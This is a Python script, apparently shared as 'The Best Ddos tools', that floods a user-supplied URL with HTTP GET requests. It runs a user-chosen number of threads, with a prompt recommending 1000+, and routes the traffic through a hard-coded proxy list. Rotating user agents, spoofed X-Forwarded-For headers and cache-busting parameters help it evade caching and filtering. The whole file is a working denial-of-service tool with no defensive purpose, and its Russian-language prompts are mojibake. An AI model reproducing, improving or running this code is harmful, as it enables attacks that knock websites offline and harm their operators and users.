import threading
import requests
import random
import socket
import os
import time
from colorama import Fore, Style, init

init()

def clear_console():
    os.system('cls' if os.name == 'nt' else 'clear')

clear_console()

banner = '''
888     888 888 888                    888    888 888    888             
888     888 888 888                    888    888 888    888             
888     888 888 888                    888    888 888    888             
888     888 888 888888 888d888 8888b.  8888888888 888888 888888 88888b.  
888     888 888 888    888P"      "88b 888    888 888    888    888 "88b 
888     888 888 888    888    .d888888 888    888 888    888    888  888 
Y88b. .d88P 888 Y88b.  888    888  888 888    888 Y88b.  Y88b.  888 d88P 
 "Y88888P"  888  "Y888 888    "Y888888 888    888  "Y888  "Y888 88888P"  
                                                                888      
                                                                888      
                                                                888                 The Best Ddos tools by:@maza_tg
'''
print(Fore.BLUE + banner + Style.RESET_ALL)

proxies = [
    '50.174.7.158:80',
    '178.48.68.61:18080',
    '50.221.230.186:80',
    '50.175.212.79:80',
    '131.14.186.11:80',
    '14.31.184.219:8081',
    '226.17.38.93:8080'
]

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15"
]

def generate_headers():
    return {
        "User-Agent": random.choice(user_agents),
        "Accept": f"text/html,application/xhtml+xml;q=0.9,image/webp,*/*;q=0.{random.randint(5,8)}",
        "Accept-Encoding": "gzip, deflate, br",
        "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
        "Referer": random.choice([
            "https://google.com/",
            "https://yandex.ru/",
            "https://facebook.com/",
            "https://twitter.com/"
        ]),
        "Connection": "keep-alive"
    }

class AttackCore:
    def __init__(self, target):
        self.target = target + f"?cache_bust={random.randint(1000000,9999999)}" if "?" in target else target + f"?rand={random.random()}"
        self.session = requests.Session()
        self.session.verify = False
        self.session.timeout = 2.5

    def flood(self):
        while True:
            try:
                proxy = {'http': f'http://{random.choice(proxies)}'}
                response = self.session.get(
                    url=self.target,
                    headers=generate_headers(),
                    proxies=proxy,
                    allow_redirects=False
                )
                print(Fore.GREEN + f"[+] {response.status_code} | {proxy['http']}" + Style.RESET_ALL, end='\r')
            except Exception as e:
                print(Fore.YELLOW + f"[~] {str(e)[:30]}".ljust(50) + Style.RESET_ALL, end='\r')

def main():
    target = input("[+] Target URL: ")
    threads = int(input("[+] Threads (ÑÐµÐºÐ¾Ð¼ÐµÐ½Ð´ÑÐµÑÑÑ 1000+): "))
    
    print(Fore.CYAN + "\n[â¢] ÐÐ½Ð¸ÑÐ¸Ð°Ð»Ð¸Ð·Ð°ÑÐ¸Ñ ÑÐ´ÐµÑ..." + Style.RESET_ALL)
    
    for _ in range(threads):
        threading.Thread(target=AttackCore(target).flood, daemon=True).start()
    
    while True: time.sleep(1)

if __name__ == "__main__":
    main()
